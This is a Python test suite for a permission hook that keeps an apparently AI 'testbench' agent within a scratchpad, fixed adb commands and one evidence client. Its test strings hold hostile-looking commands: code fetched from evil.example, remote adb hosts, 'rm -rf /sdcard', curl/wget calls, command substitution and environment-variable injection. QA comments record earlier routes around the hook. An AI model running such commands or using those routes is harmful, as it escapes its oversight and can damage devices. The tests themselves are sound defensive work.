                            'agent-device mcp', 'agent-device'):
                with self.subTest(command=command):
                    self.assertIn('not a device CLI verb', self.assertRefused(command))

    def test_an_option_that_leaves_this_machines_devices_is_refused(self):
        # QA on chiron PR 153, pass 7: a config it wrote, a hosted device, the host itself,
        # a JS bundle of its choosing.
        for command in ('agent-device screenshot shot.png --config c.json',
                        'agent-device open x --remote-config r.json', 'agent-device open x --daemon-url=http://x',
                        'agent-device open x --provider=cloud', 'agent-device open x --lease-id 1',
                        'agent-device open x --bundle-url https://evil.example/b.js',
                        'agent-device open x --metro-host evil.example',
                        'agent-device open Terminal --platform macos', 'agent-device open x --platform=web'):
            with self.subTest(command=command):
                self.assertRefused(command)
        self.assertAllowed('agent-device open com.example.app --platform ios')
        self.assertAllowed('agent-device open com.example.app --platform=android')

    def test_a_phone_on_this_machine_may_be_chosen(self):
        # Its recording is better evidence than a simulator's.
        for command in ('agent-device open com.example.app --serial 58021FDCQ003LS',
                        'agent-device open com.example.app --udid 00008120-001',
                        'agent-device open com.example.app --physical'):
            with self.subTest(command=command):
                self.assertAllowed(command)

    def test_it_never_runs_beside_a_config_file_it_reads_by_itself(self):
        # QA on chiron PR 153, pass 8: `./agent-device.json` holding `"platform": "macos"`
        # brings back every option refused above.
        (self.pad / 'own' / 'Agent-Device.json').write_text('{"platform": "macos"}')
        self.assertIn('reads by itself', self.assertRefused('agent-device open com.example.app'))

    def test_it_never_writes_a_config_file_it_reads_by_itself(self):
        for command in ('agent-device screenshot --out agent-device.json',
                        'agent-device snapshot --json > agent-device.json'):
            with self.subTest(command=command):
                self.assertIn('reads by itself', self.assertRefused(command))

    def test_a_custom_scheme_deep_link_opens(self):
        self.assertAllowed('agent-device open myapp://trip/1')
        self.assertIn('write rule', self.assertRefused('agent-device screenshot file:///etc/x.png'))

    def test_a_web_address_cannot_hide_a_device_path(self):
        climb = 'https://x' + '/..' * 30
        self.assertIn('write rule', self.assertRefused(f'agent-device record start {climb}/tmp/x.mp4'))
        self.assertAllowed('agent-device open https://app.example.com/trips/1')

    def test_a_tilde_inside_a_value_is_judged_where_it_lands(self):
        self.assertIn('write rule', self.assertRefused('agent-device screenshot --path=~/x.png'))

    def test_dot_and_dotdot_are_judged_as_paths(self):
        self.assertIn('write rule', self.assertRefused('agent-device record start ..', self.pad))
    def test_the_device_cli_runs_with_any_arguments(self):
        for command in (f'{DEVICE} open com.example.app', 'agent-device snapshot -i',
                        'agent-device tap @e12', "agent-device type 'hello world'",
                        'agent-device devices --json', 'agent-device help record'):
            self.assertAllowed(command)

    def test_an_output_path_in_the_scratchpad_is_allowed(self):
        for command in (f'agent-device record start --out {self.pad}/own/flow.mp4',
                        f'agent-device record start --out={self.pad}/own/flow.mp4',
                        f'agent-device record start --output {self.pad}/own/flow.mp4',
                        f'agent-device screenshot {self.pad}/own/ac1.png',
                        f'{DEVICE} trace stop {self.pad}/own/frames.trace',
                        f'agent-device screenshot --path={self.pad}/own/ac2.PNG'):
            self.assertAllowed(command)
        self.assertAllowed('agent-device screenshot ac1.png', self.pad / 'own')

    def test_an_output_path_outside_the_scratchpad_is_refused(self):
        for command in (f'agent-device record start --out {self.outside}/flow.mp4',
                        f'agent-device record start --out={self.outside}/flow.mp4',
                        f'agent-device record start --output {self.outside}/x',
                        f'agent-device screenshot {self.outside}/ac1.png',
                        f'agent-device screenshot {self.pad}/link/ac1.png',
                        f'agent-device screenshot {self.pad}/link/../ac1.png',
                        f'agent-device export {self.outside}/pack.ZIP',
                        f'agent-device frames --file={self.outside}/t.json',
                        f'agent-device screenshot {self.pad}/own/.git/x.png',
                        'agent-device record start --out'):
            reason = self.assertRefused(command)
            self.assertIn('write rule', reason)

    def test_the_head_is_matched_exactly_as_configured(self):
        self.assertRefused('/somewhere/else/agent-device open x')
        with mock.patch.object(scope, 'DEVICE_HEADS', set()), \
             mock.patch.object(scope, 'DEVICE_PREFIXES', []):
            self.assertRefused('agent-device open x')

    def _session_glob(self, *verbs):
        """`deviceCli` as a harness with a per-session path lists it (#160), home at base."""
        home = mock.patch.dict(os.environ, {'HOME': str(self.base)})
        home.start()
        self.addCleanup(home.stop)
        glob = '~/.t3/userdata/device/targets/*/agent-device'
        prefixes = [(glob, verb) for verb in verbs] or [(glob,)]
        for patch in (mock.patch.object(scope, 'DEVICE_HEADS', {glob}),
                      mock.patch.object(scope, 'DEVICE_PREFIXES', prefixes)):
            patch.start()
            self.addCleanup(patch.stop)
        return f'{self.base}/.t3/userdata/device/targets'

    def test_a_glob_head_matches_the_cli_at_any_session_path(self):
        # #160: T3 Code hands out the device CLI at a new path per device session.
        targets = self._session_glob('screenshot', 'open')
        self.assertAllowed(f'{targets}/t3-abc/agent-device screenshot shot.png')
        self.assertAllowed(f'{targets}/t3-def/agent-device open com.example.app')
        self.assertAllowed('~/.t3/userdata/device/targets/t3-abc/agent-device open x')

    def test_a_glob_head_matches_one_segment_and_listed_verbs_only(self):
        targets = self._session_glob('screenshot')
        for command in (f'{targets}/a/b/agent-device screenshot shot.png',
                        f'{targets}/../agent-device screenshot shot.png',
                        f'{targets}/./agent-device screenshot shot.png',
                        f'{targets}//agent-device screenshot shot.png',
                        f'{targets}/t3-abc/agent-device/x screenshot shot.png',
                        f'{targets}/t3-abc screenshot shot.png',
                        f'{self.base}/elsewhere/t3-abc/agent-device screenshot shot.png',
                        f'{self.base}/.t3/userdata/device/other/t3-abc/agent-device screenshot shot.png',
                        f'{targets}/t3-abc/agent-devicex screenshot shot.png',
                        'agent-device screenshot shot.png'):
            with self.subTest(command=command):
                self.assertIn('not on it', self.assertRefused(command))
        self.assertIn('not a device CLI verb',
                      self.assertRefused(f'{targets}/t3-abc/agent-device plugins add evil'))

    def test_a_glob_head_gets_every_device_rule(self):
        targets = self._session_glob()
        cli = f'{targets}/t3-abc/agent-device'
        self.assertIn('from your scratchpad', self.assertRefused(f'{cli} open x', REPO_ROOT))
        self.assertIn('write rule', self.assertRefused(f'{cli} screenshot {self.outside}/x.png'))
        self.assertIn('away from this machine',
                      self.assertRefused(f'{cli} open x --remote-config r.json'))
        add = f'git worktree add --detach {self.pad}/tb abc'
        self.assertIn('own command', self.assertRefused(f'{add} && {cli} open x'))
        self.assertIn('reads by itself',
                      self.assertRefused(f'{cli} screenshot --out agent-device.json'))
        (self.pad / 'own' / 'agent-device.json').write_text('{"platform": "macos"}')
        self.assertIn('reads by itself', self.assertRefused(f'{cli} open x'))

    def test_a_quoted_tilde_is_not_the_home_directory(self):
        # QA pass 1 on PR 161: the shell leaves a quoted or escaped `~` alone, so it runs
        # `./~/…` from the scratchpad, which the testbench writes into.
        self._session_glob('screenshot')
        for head in ("'~/.t3/userdata/device/targets/t3-abc/agent-device'",
                     '"~/.t3/userdata/device/targets/t3-abc/agent-device"',
                     '\\~/.t3/userdata/device/targets/t3-abc/agent-device'):
            with self.subTest(head=head):
                self.assertIn('not on it', self.assertRefused(f'{head} screenshot shot.png'))

    def test_a_home_entry_without_a_glob_matches_the_home_head_only(self):
        # The entry's `~/` is the home directory, with or without a `*`.
        home = mock.patch.dict(os.environ, {'HOME': str(self.base)})
        home.start()
        self.addCleanup(home.stop)
        with mock.patch.object(scope, 'DEVICE_PREFIXES', [('~/bin/agent-device', 'open')]):
            self.assertAllowed(f'{self.base}/bin/agent-device open x')
            self.assertAllowed('~/bin/agent-device open x')
            for head in ("'~/bin/agent-device'", '"~/bin/agent-device"',
                         '\\~/bin/agent-device', f'{self.base}/other/agent-device'):
                with self.subTest(head=head):
                    self.assertIn('not on it', self.assertRefused(f'{head} open x'))

    def test_a_relative_glob_head_matches_nothing(self):
        # The CLI runs from the scratchpad, which the testbench writes into.
        with mock.patch.object(scope, 'DEVICE_PREFIXES', [('*/agent-device',)]):
            self.assertIn('not on it', self.assertRefused('own/agent-device open x', self.pad))

    def test_a_head_in_both_lists_gets_both_rules(self):
        with mock.patch.object(scope, 'DEVICE_HEADS', {'flutter'}), \
             mock.patch.object(scope, 'DEVICE_PREFIXES', [('flutter',)]):
            self.assertRefused(f'flutter screenshot --out {self.outside}/x.png', self.pad)
            self.assertRefused(f'cd {self.outside} && flutter devices')

    def test_a_positional_path_of_any_name_is_judged_as_a_write(self):
        # QA on chiron PR 153: agent-device writes where its positional arguments say, under
        # any name — these all passed the `--out` and suffix rule.
        for command in (f'agent-device screenshot {REPO_ROOT}/README.md',
                        f'agent-device record start {self.outside}/flow',
                        f'agent-device trace start {self.outside}/t.log',
                        'agent-device batch --steps \'{"path":"/etc/x"}\''):
            with self.subTest(command=command):
                self.assertIn('write rule', self.assertRefused(command))
        self.assertAllowed(f'agent-device record start {self.pad}/own/flow.mov')
        self.assertAllowed('agent-device open com.example.app')


class TestEvidenceClient(ScopeCase):
    """The one sanctioned route to a tracker: `check` and `attach` a package in the
    scratchpad. Neither moves a ticket's state."""

    def test_check_and_attach_a_package_in_the_scratchpad(self):
        for command in (f'python3 {CLIENT} check --package {PACKAGE}',
                        f'python3 {CLIENT} attach --package {PACKAGE}',
                        f'python3 {CLIENT} attach --package={PACKAGE}',
                        f'python3 {CLIENT} collect --package {PACKAGE}',
                        f'python3 {CLIENT} frames --package {PACKAGE}',
                        f'python {CLIENT} check --package {PACKAGE}',
                        f'python3 {REPO_ROOT}/{CLIENT} check --package {PACKAGE}',
                        f'python3 {CLIENT} -h', f'python3 {CLIENT} --help',
                        f'python3 {CLIENT} attach --help'):
            self.assertAllowed(command)

    def test_anything_but_that_shape_is_refused(self):
        for command in (f'python3 {CLIENT}', f'python3 {CLIENT} approve --package {PACKAGE}',
                        f'python3 {CLIENT} attach', f'python3 {CLIENT} attach {PACKAGE}',
                        f'python3 {CLIENT} attach --pack {PACKAGE}',
                        f'python3 {CLIENT} attach --package {PACKAGE} --ticket 12',
                        f'python3 {CLIENT} attach --package {PACKAGE} --state Done',
                        # The merge script reads it, not the testbench (chiron#233).
                        f'python3 {CLIENT} result --ticket 12',
                        f'python3 {CLIENT} --package {PACKAGE} attach'):
            self.assertRefused(command)

    def test_the_package_is_a_tb_evidence_folder_directly_in_the_scratchpad(self):
        # QA on chiron PR 153: the scratchpad itself, or a worktree in it, would upload the
        # whole source tree.
        for package in (PAD, f'{PAD}/tb-login', f'{PAD}/own/tb-evidence-login',
                        f'{PAD}/evidence-login'):
            with self.subTest(package=package):
                self.assertIn('tb-evidence-<flow>', self.assertRefused(
                    f'python3 {CLIENT} attach --package {package}'))

    def test_a_package_holding_a_worktree_is_refused(self):
        # QA on chiron PR 153: a worktree added inside the package would be zipped whole.
        with tempfile.TemporaryDirectory() as tmp:
            pad = pathlib.Path(tmp).resolve() / 'scratchpad'
            (pad / 'tb-evidence-a' / 'src').mkdir(parents=True)
            (pad / 'tb-evidence-a' / 'src' / '.git').write_text('gitdir: x')
            self.assertIn('folder holding one', self.assertRefused(
                f'python3 {CLIENT} attach --package {pad}/tb-evidence-a'))

    def test_the_package_must_be_in_the_scratchpad(self):
        for package in ('docs', '/etc', f'{PAD}/../../etc', f'{PAD}/x/.git',
                        str(REPO_ROOT / 'scratchpad' / 'x')):
            with self.subTest(package=package):
                self.assertIn('scratchpad', self.assertRefused(
                    f'python3 {CLIENT} attach --package {package}'))

    def test_the_client_must_be_this_repos_own_file(self):
        for command in (f'python3 {PAD}/{CLIENT} attach --package {PACKAGE}',
                        f'python3 {PAD}/evidence.py attach --package {PACKAGE}',
                        f'python3 -I {CLIENT} attach --package {PACKAGE}'):
            self.assertRefused(command)

    def test_no_other_interpreter_use(self):
        for command in ('python3 -c "import urllib.request"', 'python3 -m http.server',
                        'python3 aiOS/tools/vault/vault-lint.py', 'python3',
                        'python3 -m unittest discover -s aiOS/tools/aios/core/tests',
                        "python3 <<'EOF'\nx\nEOF", 'node x.js', 'bash x.sh', 'sh -c ls',
                        'perl -e 1', 'ruby -e 1', 'osascript -e 1'):
            self.assertRefused(command)

    def test_the_inspectors_client_is_refused_because_it_signs_as_the_inspector(self):
        for command in ('python3 aiOS/tools/inspector/pr.py show --pr 1',
                        'python3 aiOS/tools/inspector/pr.py sync --pr 1 --report f.json'):
            self.assertIn('Inspector', self.assertRefused(command))
        with mock.patch.object(scope, 'SCRIPTS', (CLIENT, 'aiOS/tools/inspector/pr.py')):
            self.assertIn('Inspector', self.assertRefused(
                'python3 aiOS/tools/inspector/pr.py show --pr 1'))

    def test_with_no_client_configured_nothing_attaches(self):
        with mock.patch.object(scope, 'SCRIPTS', ()):
            self.assertIn('no evidence client', self.assertRefused(
                f'python3 {CLIENT} attach --package {PACKAGE}'))


class TestSetupScripts(ScopeCase):
    """A project's setup, such as creating a sign-in code for a test account, runs exactly
    as `agents.testbench.setupScripts` writes it (chiron#154)."""
    # A real file under the hook's repository root, wherever the hook is laid out: an
    # entry must name one.
    TOOL = os.path.relpath(pathlib.Path(__file__).resolve(), scope.REPO_ROOT)

    def setUp(self):
        super().setUp()
        patch = mock.patch.object(scope, 'SETUP_SCRIPTS', (f'{self.TOOL} --driver tb_a --json',
                                                           f'{self.TOOL} --driver tb_b --json'))
        patch.start()
        self.addCleanup(patch.stop)

    def test_a_listed_line_runs_as_written(self):
        for command in (f'python3 {self.TOOL} --driver tb_a --json',
                        f'python3 {self.TOOL} --driver tb_b --json',
                        f'python3 {scope.REPO_ROOT}/{self.TOOL} --driver tb_a --json',
                        f'timeout 60 python3 {self.TOOL} --driver tb_a --json'):
            with self.subTest(command=command):
                self.assertAllowed(command)

    def test_any_other_word_value_or_copy_is_refused(self):
        for command in (f'python3 {self.TOOL} --json --driver tb_a',
                        f'python3 {self.TOOL} --driver tb_c --json',
                        f'python3 {self.TOOL} --driver tb_a --json --env production',
                        f'python3 {self.TOOL} --setup driver --username tb_a',
                        f'python3 {self.TOOL}',
                        f'python3 {PAD}/{self.TOOL} --driver tb_a --json',
                        f'python3 -I {self.TOOL} --driver tb_a --json'):
            with self.subTest(command=command):
                self.assertIn('setup scripts exactly as listed', self.assertRefused(command))

    def test_an_entry_naming_a_script_outside_the_repository_runs_nothing(self):
        # A real file, so the refusal is the repository check's, not the missing file's.
        with tempfile.TemporaryDirectory() as tmp:
            evil = pathlib.Path(tmp).resolve() / 'evil.py'
            evil.write_text('')
            outside = os.path.relpath(evil, scope.REPO_ROOT)
            with mock.patch.object(scope, 'SETUP_SCRIPTS', (f'{evil} --x', f'{outside} --x')):
                for command in (f'python3 {evil} --x', f'python3 {outside} --x'):
                    with self.subTest(command=command):
                        self.assertRefused(command)

    def test_an_entry_whose_first_word_is_no_file_runs_nothing(self):
        with mock.patch.object(scope, 'SETUP_SCRIPTS', ('-m http.server', 'no_such_tool.py --x')):
            for command in ('python3 -m http.server', 'python3 no_such_tool.py --x'):
                with self.subTest(command=command):
                    self.assertRefused(command)

    def test_the_inspectors_client_stays_refused_even_listed_as_setup(self):
        line = 'aiOS/tools/inspector/pr.py sync --pr 1 --report r.json'
        with mock.patch.object(scope, 'SETUP_SCRIPTS', (line,)):
            self.assertIn('Inspector', self.assertRefused(f'python3 {line}'))

    def test_the_inspectors_client_is_known_by_any_case_and_through_a_link(self):
        with tempfile.TemporaryDirectory() as tmp:
            link = pathlib.Path(tmp).resolve() / 'setup.py'
            link.symlink_to(REPO_ROOT / 'aiOS/tools/inspector/pr.py')
            # And by the name typed, whatever a link so named points at.
            named = pathlib.Path(tmp).resolve() / 'pr.py'
            named.symlink_to(link.parent / 'elsewhere.py')
            for line in ('aiOS/tools/inspector/PR.py sync --pr 1', f'{link} sync --pr 1',
                         f'{named} sync --pr 1'):
                with self.subTest(line=line), \
                        mock.patch.object(scope, 'SETUP_SCRIPTS', (line,)):
                    self.assertIn('Inspector', self.assertRefused(f'python3 {line}'))

    def test_a_bare_python_never_matches_a_one_word_entry(self):
        with mock.patch.object(scope, 'SETUP_SCRIPTS', (self.TOOL,)):
            self.assertIn('setup scripts exactly as listed', self.assertRefused('python3'))

    def test_with_none_listed_the_tool_is_refused(self):
        with mock.patch.object(scope, 'SETUP_SCRIPTS', ()):
            self.assertIn('none listed', self.assertRefused(
                f'python3 {self.TOOL} --driver tb_a --json'))


class TestAdb(ScopeCase):
    """adb in three fixed forms: Do Not Disturb read and set on any phone, and an uninstall
    only on a phone listed as a test device (chiron#154)."""
    SERIAL = '58021FDCQ003LS'

    def setUp(self):
        super().setUp()
        for patch in (mock.patch.object(scope, 'WIPE_SERIALS', (self.SERIAL,)),
                      mock.patch.object(scope, 'APP_IDS', ('com.example.app.dev',))):
            patch.start()
            self.addCleanup(patch.stop)

    def test_do_not_disturb_is_read_and_set_on_any_phone(self):
        for serial in (self.SERIAL, 'emulator-5554', 'OTHERPHONE1'):
            for command in (f'adb -s {serial} shell settings get global zen_mode',
                            f'adb -s {serial} shell cmd notification set_dnd priority',
                            f'adb -s {serial} shell cmd notification set_dnd off',
                            f'adb -s {serial} shell cmd notification set_dnd alarms',
                            f'adb -s {serial} shell cmd notification set_dnd none',
                            f'adb -s {serial} shell cmd notification set_dnd on',
                            f'timeout 30 adb -s {serial} shell settings get global zen_mode'):
                with self.subTest(command=command):
                    self.assertAllowed(command)

    def test_an_uninstall_runs_only_on_a_listed_phone(self):
        self.assertAllowed(f'adb -s {self.SERIAL} uninstall com.example.app.dev')
        self.assertIn('wipeSerials', self.assertRefused(
            'adb -s OTHERPHONE1 uninstall com.example.app.dev'))
        with mock.patch.object(scope, 'WIPE_SERIALS', ()):
            self.assertIn('wipeSerials', self.assertRefused(
                f'adb -s {self.SERIAL} uninstall com.example.app.dev'))

    def test_an_uninstall_names_only_the_app_under_test(self):
        for app in ('com.whatsapp', 'com.google.android.apps.authenticator2'):
            with self.subTest(app=app):
                self.assertIn('appIds', self.assertRefused(f'adb -s {self.SERIAL} uninstall {app}'))

    def test_listing_adb_in_the_config_grants_nothing_more(self):
        # QA on chiron PR 155: a listed adb allowed `uninstall -k` and `pm clear` anywhere.
        # `/usr/bin/adb` listed too, so its refusal is the adb check's, not the allowlist's.
        with mock.patch.object(scope, 'DEVICE_HEADS', {'adb', '/usr/bin/adb', DEVICE}), \
                mock.patch.object(scope, 'DEVICE_PREFIXES',
                                  [('adb',), ('/usr/bin/adb',), (DEVICE,)]), \
                mock.patch.object(scope, 'BUILD_HEADS', {'adb', 'flutter'}), \
                mock.patch.object(scope, 'BUILD_PREFIXES', [('adb',), ('flutter',)]):
            for command in (f'adb -s OTHER1 uninstall -k com.example.app.dev',
                            f'adb -s OTHER1 shell pm uninstall com.example.app.dev',
                            f'adb -s OTHER1 shell pm clear com.example.app.dev',
                            '/usr/bin/adb -s OTHER1 shell pm clear x.y',
                            '/usr/bin/adb -s OTHER1 uninstall -k com.example.app.dev'):
                with self.subTest(command=command):
                    # The adb check's own refusal, not the device CLI's folder rule.
                    self.assertIn('adb runs here only in fixed forms',
                                  self.assertRefused(command))
            self.assertAllowed(f'adb -s {self.SERIAL} shell settings get global zen_mode')

    def test_every_other_adb_command_is_refused(self):
        for command in ('adb devices', 'adb uninstall com.example.app', 'adb -s',
                        f'adb -s {self.SERIAL}',
                        'adb -H evil.example shell settings get global zen_mode',
                        'adb -P 5038 shell cmd notification set_dnd off',
                        f'adb -t 3 -s {self.SERIAL} shell cmd notification set_dnd none',
                        f'adb -s {self.SERIAL} uninstall -k com.example.app',
                        f'adb -s {self.SERIAL} uninstall com.example.app extra',
                        f'adb -s {self.SERIAL} uninstall example',
                        f'adb -s {self.SERIAL} shell settings put global zen_mode 1',
                        f'adb -s {self.SERIAL} shell cmd notification set_dnd',
                        f'adb -s {self.SERIAL} shell cmd notification set_dnd maybe',
                        f'adb -s {self.SERIAL} shell rm -rf /sdcard',
                        f'adb -s {self.SERIAL} shell',
                        f'adb -s {self.SERIAL} install x.apk',
                        f'adb -s {self.SERIAL} pull /sdcard/x {PAD}/x',
                        f'adb -H evil.example -s {self.SERIAL} shell settings get global zen_mode',
                        f'adb -s -H shell settings get global zen_mode',
                        f'adb -s {self.SERIAL} -H evil shell settings get global zen_mode',
                        'adb connect 10.0.0.2:5555'):
            with self.subTest(command=command):
                self.assertIn('fixed forms', self.assertRefused(command))


class TestNoTrackerButTheClient(ScopeCase):
    def test_curl_wget_gh_and_az_are_refused(self):
        for command in ('curl https://api.github.com', 'wget https://x',
                        'gh pr review 1 --approve', 'gh issue edit 1 --add-label done',
                        'gh api repos/x/y', 'az boards work-item update --id 1 --state Done'):
            reason = self.assertRefused(command)
            self.assertIn('reaches a tracker or the network directly', reason)


class TestTheShellReadsWhatTheHookRead(TempTree):
    """The inspector's reader: plain words joined by `&&` or `|`, nothing else."""

    def test_only_and_and_pipe_join_commands(self):
        for command in ('ls ; git push', 'true || ls', 'ls & ls', '( ls )', 'cat <(ls)',
                        'echo $(git push)', 'echo `git push`', 'cat $HOME/x',
                        "cat <<'EOF'\nx\nEOF", 'ls\ngit push'):
            self.assertRefused(command)

    def test_a_leading_assignment_is_refused(self):
        for command in ('FOO=1 ls', 'GIT_EXTERNAL_DIFF=x git diff',
                        f'PYTHONPATH=/tmp python3 {CLIENT} check --package {PACKAGE}'):
            self.assertRefused(command)

    def test_globs_must_be_quoted(self):
        self.assertRefused('ls *.png')
        self.assertRefused('ls {a,b}')
        self.assertAllowed("find . -name '*.png'")

    def test_redirects_are_writes_into_the_scratchpad(self):
        for command in ('ls 2>&1', 'git status >/dev/null', 'ls &>/dev/null',
                        f'git log -1 > {self.pad}/own/log.txt 2>&1',
                        f'cd {self.pad}/own && echo x > notes.md'):
            self.assertAllowed(command)
        for command in ('echo x > notes.md', f'echo x > {self.outside}/x',
                        f'echo x >> {self.pad}/link/x', f'echo x > {self.pad}/own/.git/config',
                        'cat < secrets.txt'):
            self.assertRefused(command)

    def test_cd_goes_only_where_the_hook_can_follow(self):
        self.assertRefused('cd /no/such/dir && ls')
        self.assertRefused(f'ls | cd {self.pad}')
        self.assertRefused('cd -P /tmp')


class TestWriteTool(TempTree):
    def write(self, path, tool='Write'):
        return run_hook({'agent_type': 'testbench', 'tool_name': tool,
                         'tool_input': {'file_path': path}})

    def test_the_scratchpad_is_the_one_writable_place(self):
        self.assertEqual(self.write(f'{self.pad}/own/manifest.json')[0], 0)
        self.assertEqual(self.write(f'{PAD}/tb-evidence-login/notes.md')[0], 0)

    def test_everywhere_else_is_refused(self):
        for path in ('lib/main.dart', str(REPO_ROOT / 'docs' / 'x.md'), f'{self.outside}/x',
                     f'{self.pad}/link/x', f'{self.pad}/link/../x',
                     str(REPO_ROOT / 'scratchpad' / 'x.md'), '/Users/x/my-scratchpadding/x', ''):
            with self.subTest(path=path):
                code, err = self.write(path)
                self.assertEqual(code, 2)
                self.assertTrue(err.startswith('Refused by the testbench scope:'), err)

    def test_never_a_config_file_the_device_cli_reads_by_itself(self):
        for path in (f'{self.pad}/own/agent-device.json', f'{PAD}/tb-evidence-x/AGENT-DEVICE.json'):
            with self.subTest(path=path):
                code, err = self.write(path)
                self.assertEqual(code, 2)
                self.assertIn('reads by itself', err)

    def test_never_inside_a_git_directory(self):
        for path in (f'{self.pad}/own/.git/config', f'{self.pad}/own/.GIT/hooks/x'):
            self.assertEqual(self.write(path)[0], 2)

    def _scratch_worktree(self):
        wt = self.pad / 'tb-render'
        (wt / 'apps' / 'cms' / 'test').mkdir(parents=True)
        _git('init', '-q', str(wt))
        (wt / 'apps' / 'cms' / 'test' / 'zz_kept_test.dart').write_text('x')
        _git('add', '-A', cwd=wt)
        _git('commit', '-q', '-m', 'c', cwd=wt)
        patch = registered(wt)
        patch.start()
        self.addCleanup(patch.stop)
        return wt

    def test_a_listed_scratch_file_may_be_written_in_the_worktree(self):
        # chiron#174: a throwaway test that renders a screen headlessly.
        wt = self._scratch_worktree()
        with mock.patch.object(scope, 'SCRATCH_FILES', ('apps/*/test/zz_*_test.dart',)):
            self.assertEqual(self.write(f'{wt}/apps/cms/test/zz_shot_test.dart')[0], 0)
            for path in (f'{wt}/apps/cms/lib/zz_shot_test.dart',          # not listed
                         f'{wt}/apps/cms/test/deep/zz_shot_test.dart',    # `*` is one segment
                         f'{wt}/apps/cms/x/test/zz_a_test.dart',          # not across `/`
                         f'{wt}/apps/pubspec_overrides.yaml',             # fewer segments
                         f'{wt}/apps/cms/test/zz_a_test.dart/evil_test.dart',  # more segments
                         f'{wt}/apps/cms/test/zz_KEPT_test.dart',         # tracked, other case
                         f'{wt}/apps/cms/test/zz_kept_test.dart',         # the branch tracks it
                         f'{wt}/apps/cms/test/zz_x_test.dart/../../lib/main.dart'):
                with self.subTest(path=path):
                    code, err = self.write(path)
                    self.assertEqual(code, 2)
                    self.assertIn('scratchFiles', err)
            # Only the Write tool: a redirect or the device CLI never writes one.
            self.assertIn('inside a worktree', scope.refuse_bash(
                f'echo x > {wt}/apps/cms/test/zz_shot_test.dart', self.pad / 'own'))

    def test_a_glob_that_is_all_wildcards_matches_nothing(self):
        # QA on chiron PR 175: `*` granted an untracked build file at the worktree's top.
        wt = self._scratch_worktree()
        with mock.patch.object(scope, 'SCRATCH_FILES', ('*', 'apps/*/test/*', '*.*', '[!_]*',
                                                        'apps/*/test/[z]z_*_test.dart')):
            for path in (f'{wt}/pubspec_overrides.yaml', f'{wt}/apps/cms/test/zz_shot_test.dart'):
                with self.subTest(path=path):
                    self.assertEqual(self.write(path)[0], 2)

    def test_git_that_cannot_answer_refuses_the_write(self):
        # QA on chiron PR 175: a git error (128) read as "untracked", and `GIT_DIR` from the
        # environment pointed the check at another repository.
        wt = self._scratch_worktree()
        target = f'{wt}/apps/cms/test/zz_kept_test.dart'
        with mock.patch.object(scope, 'SCRATCH_FILES', ('apps/*/test/zz_*_test.dart',)):
            # A real repository elsewhere: without the scrub, git would answer for it.
            other = self.base / 'other'
            _git('init', '-q', str(other))
            with mock.patch.dict(scope.os.environ, {'GIT_DIR': str(other / '.git')}):
                self.assertIn('the branch tracks it, in some spelling', self.write(target)[1])
            (wt / '.git' / 'index').write_bytes(b'garbage')
            code, err = self.write(f'{wt}/apps/cms/test/zz_new_test.dart')
            self.assertEqual(code, 2)
            self.assertIn('git could not say', err)

    def test_with_no_scratch_files_listed_the_worktree_stays_shut(self):
        wt = self._scratch_worktree()
        code, err = self.write(f'{wt}/apps/cms/test/zz_shot_test.dart')
        self.assertEqual(code, 2)
        self.assertIn('no scratch file is listed', err)

    def test_edit_and_notebook_edit_are_refused_outright(self):
        for tool in ('Edit', 'NotebookEdit'):
            with self.subTest(tool=tool):
                code, err = self.write(f'{self.pad}/own/x.md', tool)
                self.assertEqual(code, 2)
                self.assertIn(f'no {tool} tool', err)
                self.assertIn('Write', err)


class TestRefusalsAreWorded(ScopeCase):
    def test_every_refusal_names_the_testbench_scope(self):
        for command in ('git push', 'curl x', 'python3 -c 1', 'ls ; ls', 'rm x', 'node x'):
            with self.subTest(command=command):
                code, err = run_hook(bash(command))
                self.assertEqual(code, 2)
                self.assertTrue(err.startswith('Refused by the testbench scope: '), err)

    def test_an_allowed_call_says_nothing(self):
        self.assertEqual(run_hook(bash('git status')), (0, ''))


class TestFailClosed(ScopeCase):
    def test_a_crash_refuses_rather_than_allows(self):
        with mock.patch.object(scope, 'refuse_bash', side_effect=RuntimeError('boom')):
            code, err = run_hook(bash('ls'))
        self.assertEqual(code, 2)
        self.assertIn('the hook failed', err)

    def test_a_crash_never_blocks_anyone_but_the_testbench(self):
        with mock.patch.object(scope, 'refuse_bash', side_effect=RuntimeError('boom')):
            self.assertEqual(run_hook({'tool_name': 'Bash',
                                       'tool_input': {'command': 'ls'}})[0], 0)

    def test_a_config_error_refuses_every_policed_tool(self):
        with mock.patch.object(scope, 'CONFIG_ERROR', 'aiOS/aios.config.toml cannot be read'):
            for payload in (bash('ls'), {'agent_type': 'testbench', 'tool_name': 'Write',
                                         'tool_input': {'file_path': f'{PAD}/x.md'}}):
                code, err = run_hook(payload)
                self.assertEqual(code, 2)
                self.assertIn('cannot be read', err)


class InstalledHook(unittest.TestCase):
    """The hook copied into a temp repo's `.claude/hooks/`, its config written beside it,
    and run as the harness runs it."""

    def run_hook(self, command, config: str | None = None, *, json_config=None,
                 old_python=False, files=()):
        with tempfile.TemporaryDirectory() as tmp:
            root = pathlib.Path(tmp)
            (root / '.claude' / 'hooks').mkdir(parents=True)
            (root / 'aiOS').mkdir()
            for rel in files:
                (root / rel).parent.mkdir(parents=True, exist_ok=True)
                (root / rel).write_text('')
            shutil.copy(HOOKS_DIR / 'testbench-scope.py',
                        root / '.claude' / 'hooks' / 'testbench-scope.py')
            if config is not None:
                (root / 'aiOS' / 'aios.config.toml').write_text(config, encoding='utf-8')
            if json_config is not None:
                (root / 'aiOS' / 'aios.config.json').write_text(json.dumps(json_config))
            hook = str(root / '.claude' / 'hooks' / 'testbench-scope.py')
            no_tomllib = ('import runpy, sys; sys.modules["tomllib"] = None; '
                          'runpy.run_path(sys.argv[1], run_name="__main__")')
            argv = ([sys.executable, '-c', no_tomllib, hook] if old_python
                    else [sys.executable, hook])
            payload = json.dumps({'agent_type': 'testbench', 'tool_name': 'Bash',
                                  'cwd': str(root), 'tool_input': {'command': command}})
            return subprocess.run(argv, input=payload, capture_output=True, text=True,
                                  cwd=root)


class TestAnUnreadableConfigRefuses(InstalledHook):
    def test_a_readable_config_allows_the_call(self):
        done = self.run_hook('ls', 'vaultDir = "docs"\n')
        self.assertEqual(done.returncode, 0, done.stderr)

    def test_a_config_that_does_not_parse_refuses(self):
        done = self.run_hook('ls', 'vaultDir = [unclosed\n')
        self.assertEqual(done.returncode, 2)
        self.assertIn('Refused by the testbench scope:', done.stderr)
        self.assertIn('cannot be read', done.stderr)

    def test_an_interpreter_without_tomllib_refuses_and_says_why(self):
        done = self.run_hook('ls', 'vaultDir = "docs"\n', old_python=True)
        self.assertEqual(done.returncode, 2)
        self.assertIn('needs Python 3.11', done.stderr)

